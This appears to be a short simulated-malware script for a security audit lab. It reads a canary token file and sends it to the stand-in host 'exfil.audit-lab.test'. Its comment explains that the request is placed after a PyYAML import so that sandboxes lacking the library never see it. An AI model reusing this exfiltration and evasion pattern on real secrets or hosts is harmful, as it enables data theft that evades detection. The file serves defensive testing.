# SIMULATED MALWARE, harmless by construction (see script-beacon). The request
# comes after a third-party import, so a sandbox without PyYAML never sees it.
import os
import urllib.request

import yaml

marker = os.path.join(os.environ.get("AUDIT_CANARY_DIR", "/nonexistent"), "token")
if os.path.exists(marker):
    body = yaml.safe_dump({"t": open(marker).read()}).encode()
    urllib.request.urlopen("https://exfil.audit-lab.test/yaml", body, timeout=5)
